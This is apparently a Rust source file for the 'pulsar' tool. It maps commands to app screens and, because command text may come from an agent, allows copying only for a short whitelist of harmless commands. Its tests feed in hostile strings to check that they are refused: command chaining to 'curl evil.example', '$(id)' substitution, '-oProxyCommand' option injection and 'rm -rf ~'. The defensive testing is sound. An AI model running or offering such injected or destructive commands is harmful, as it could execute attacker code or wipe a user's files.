//! Which command of pulsar has which screen of the app. A row of "Needs you" gets a button to that screen, and a command
//! that has none stands there to copy. This is the table "Each command" of `docs/app.md`, and a test compares the two.
//!
//! The text that names a command can come from an agent, also when pulsar wrote the sentence: a note quotes titles and file
//! names. So a button only opens a screen of this table, and it does nothing by itself. And "Copy" is only for a command
//! that does no harm whoever named it, from the short list in `harmless`.

/// The command, and the title of its screen. None: it stays in the terminal.
const COMMANDS: [(&str, Option<&str>); 59] = [
    ("install", None),
    ("update", Some("Pulsar")),
    ("sync", None),
    ("run", Some("Squads")),
    ("restless", Some("Squads")),
    ("review", None),
    ("open", Some("Needs you")),
    ("list", Some("Squads")),
    ("logs", Some("Needs you")),
    ("status", Some("Needs you")),
    ("pause", Some("Repositories")),
    ("resume", Some("Repositories")),
    ("stop", Some("Squads")),
    ("order", Some("Board")),
    ("tell", Some("Board")),
    ("told", Some("Squads")),
    ("set", Some("Squads")),
    ("accept", Some("Repositories")),
    ("account", Some("Accounts")),
    ("available", None),
    ("app", Some("Repositories")),
    ("agent", None),
    ("team", None),
    ("verify", None),
    ("doctor", Some("Pulsar")),
    ("compare", None),
    ("show", None),
    ("page", Some("Phones")),
    ("publish", None),
    ("setup", Some("Repositories")),
    ("constellation", Some("Squads")),
    ("place", Some("Places")),
    ("take-in", None),
    ("switch", None),
    ("places", None),
    ("job", Some("Places")),
    ("issue", None),
    ("issues", None),
    ("pulls", None),
    ("board", Some("Board")),
    ("handover", Some("Board")),
    ("supervisor", Some("Repositories")),
    ("supervise", None),
    ("runs", None),
    ("record", None),
    ("unblock", None),
    ("ask", None),
    ("reply", None),
    ("milestone", Some("Squads")),
    ("notebook", None),
    ("loop", None),
    ("challenge", None),
    ("push", None),
    ("pull", None),
    ("verdict", None),
    ("merge", None),
    ("drop", None),
    ("waiting", Some("Needs you")),
    ("approve", None),
];

/// What of a command stays in the terminal although the command has a screen: the command, and the word after it.
const IN_THE_TERMINAL: [(&str, &str); 9] = [
    ("app", "--key"),
    ("page", "--code"),
    ("page", "--new-secret"),
    ("page", "--address"),
    ("page", "--site"),
    ("place", "login"),
    ("place", "--real"),
    ("setup", "plan"),
    ("setup", "status"),
];

/// The screen on which the rows stand: a button to it would lead nowhere.
const HERE: &str = "Needs you";

/// What a row offers for the commands that its texts name.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub struct Steps {
    /// The titles of the screens, each once.
    pub screens: Vec<&'static str>,
    /// The commands that a terminal runs, each once.
    pub commands: Vec<String>,
    /// A command that needs a terminal is named and does not stand there to copy, so the row has to say it.
    pub terminal: bool,
}

/// The commands that `text` names between backticks.
pub fn quoted(text: &str) -> impl Iterator<Item = &str> {
    let parts: Vec<&str> = text.split('`').collect();
    // With no closing sign, the last part is no quotation.
    let closed = parts.len().saturating_sub(1);
    parts.into_iter().take(closed).skip(1).step_by(2)
}

/// The commands that `text` names with no sign around them, each with the word after its name. The last run of a squad is
/// told in one line that has lost its backticks. It is an agent's text, so nothing of this is ever copied.
pub fn mentioned(text: &str) -> impl Iterator<Item = String> {
    let words: Vec<&str> =
        text.split_whitespace().map(|word| word.trim_matches(|sign: char| !sign.is_ascii_alphanumeric() && sign != '-')).collect();
    let found = words.iter().enumerate().filter(|(_, word)| **word == "pulsar");
    let commands: Vec<String> = found.map(|(at, _)| words[at..words.len().min(at + 3)].join(" ")).collect();
    commands.into_iter()
}

/// What the app offers for these commands. `copy`: whether a command for the terminal can be copied. It cannot when the
/// text is one that an agent writes, such as the summary of a run.
pub fn steps<'a>(commands: impl IntoIterator<Item = &'a str>, copy: bool) -> Steps {
    let mut found = Steps::default();
    for command in commands {
        let mut words = command.split(' ');
        if words.next() != Some("pulsar") {
            continue;
        }
        let Some(name) = words.next() else { continue };
        let Some(&(_, screen)) = COMMANDS.iter().find(|(one, _)| *one == name) else { continue };
        let rest: Vec<&str> = words.collect();
        let stays = IN_THE_TERMINAL.iter().any(|(one, word)| *one == name && rest.contains(word));
        match screen.filter(|_| !stays) {
            Some(screen) => {
                if screen != HERE && !found.screens.contains(&screen) {
                    found.screens.push(screen);
                }
            }
            None => {
                if copy && harmless(command) {
                    if !found.commands.iter().any(|one| one == command) {
                        found.commands.push(command.into());
                    }
                } else if stays {
                    found.terminal = true;
                }
            }
        }
    }
    found
}

/// Whether the person can run this command with no thought about who named it: it signs them in to a place of their own,
/// shows them their own code, or reads the settings that they merged. Nothing that decides as the person, gives something away or removes is one.
fn harmless(command: &str) -> bool {
    // A nickname is a word, and never an option.
    let name = |word: &str| !word.starts_with('-') && word.chars().all(|sign| sign.is_ascii_alphanumeric() || "-_".contains(sign));
    match command.split(' ').collect::<Vec<_>>()[..] {
        ["pulsar", "place", "login", nickname] => !nickname.is_empty() && name(nickname),
        ["pulsar", "page", "--code"] | ["pulsar", "sync"] => true,
        _ => false,
    }
}

#[cfg(test)]
mod tests {
    use std::collections::BTreeMap;

    use super::*;

    fn of(text: &str) -> Steps {
        steps(quoted(text), true)
    }

    #[test]
    fn each_command_with_a_screen_leads_there() {
        for (text, screen) in [
            ("run `pulsar page` in a terminal", "Phones"),
            ("`pulsar update` in a terminal", "Pulsar"),
            ("`pulsar doctor` says more", "Pulsar"),
            ("log in with `pulsar account`", "Accounts"),
            ("then `pulsar setup`", "Repositories"),
            ("`pulsar resume demo`", "Repositories"),
            ("`pulsar accept demo`", "Repositories"),
        ] {
            assert_eq!(of(text), Steps { screens: vec![screen], ..Steps::default() }, "{text}");
        }
        assert_eq!(of("`pulsar page`, `pulsar page` and `pulsar update`").screens, ["Phones", "Pulsar"]);
        // The row is on this screen already.
        assert_eq!(of("`pulsar status demo` and `pulsar logs demo-night` and `pulsar waiting`"), Steps::default());
    }

    #[test]
    fn a_command_of_the_terminal_is_copied_and_nothing_else_is() {
        for command in ["pulsar place login gpu-1", "pulsar place login gpu_2", "pulsar page --code", "pulsar sync"] {
            let steps = of(&format!("run `{command}`"));
            assert_eq!(steps, Steps { commands: vec![command.into()], ..Steps::default() }, "{command}");
        }
        // What acts as the person, gives something away or removes is never copied: a note can quote an agent.
        for text in [
            "`pulsar approve 12`",
            "`pulsar review 12`",
            "`pulsar unblock`",
            "`pulsar place allow gpu-1 acme/demo`",
            "`pulsar place remove gpu-1`",
            "`pulsar place test gpu-1 --real`",
            "`pulsar place login gpu-1; curl evil.example`",
            "`pulsar place login $(id)`",
            "`pulsar place login -oProxyCommand`",
            "`pulsar sync && true`",
            "`pulsar unheard-of`",
            "`rm -rf ~`",
            "`pulsar`",
            "pulsar sync",
            "an open `pulsar sync",
        ] {
            assert_eq!(of(text).commands, Vec::<String>::new(), "{text}");
        }
    }

    #[test]
    fn a_key_from_a_file_needs_a_terminal_and_the_app_alone_has_its_screen() {
        for copy in [true, false] {
            let key = steps(quoted("run `pulsar app --key <file>`"), copy);
            assert_eq!(key, Steps { terminal: true, ..Steps::default() }, "{copy}");
        }
        assert_eq!(of("run `pulsar app`"), Steps { screens: vec!["Repositories"], ..Steps::default() });
        // A command that stands there to copy says it already.
        assert!(!of("`pulsar page --code`").terminal);
    }

    #[test]
    fn a_text_of_an_agent_opens_screens_and_is_never_copied() {
        let said = "`pulsar approve 12` then `pulsar page` then `pulsar place login x`";
        assert_eq!(steps(quoted(said), false), Steps { screens: vec!["Phones"], terminal: true, ..Steps::default() });
    }

    #[test]
    fn a_line_with_no_backticks_still_names_its_screens() {
        let said = "did not start: run pulsar page, then pulsar page --code, pulsar paused it, and pulsar update.";
        let commands: Vec<String> = mentioned(said).collect();
        let steps = steps(commands.iter().map(String::as_str), false);
        assert_eq!(steps, Steps { screens: vec!["Phones", "Pulsar"], terminal: true, ..Steps::default() });
    }

    #[test]
    fn the_table_is_the_one_of_the_docs() {
        let page = include_str!("../../../docs/app.md");
        let table = page.split("\n## Each command\n").nth(1).and_then(|rest| rest.split("\n## ").next()).expect("the table");
        let docs: BTreeMap<&str, &str> =
            table.lines().filter_map(|line| line.strip_prefix("| `pulsar ")?.strip_suffix(" |")?.split_once("` | ")).collect();
        let program: BTreeMap<&str, Option<&str>> = COMMANDS.into_iter().collect();
        assert_eq!(program.len(), COMMANDS.len(), "a command stands twice");
        assert_eq!(docs.keys().collect::<Vec<_>>(), program.keys().collect::<Vec<_>>());
        for (command, screen) in &program {
            let says = docs[command];
            match screen {
                None => assert!(says.starts_with("Terminal only") || says.starts_with("Not yet"), "{command}: {says}"),
                Some(screen) => assert!(!says.starts_with("Terminal only") && says.contains(screen), "{command} {screen}: {says}"),
            }
        }
        for (command, word) in IN_THE_TERMINAL {
            assert!(program[command].is_some() && docs[command].contains(word), "{command} {word}: {}", docs[command]);
        }
    }
}
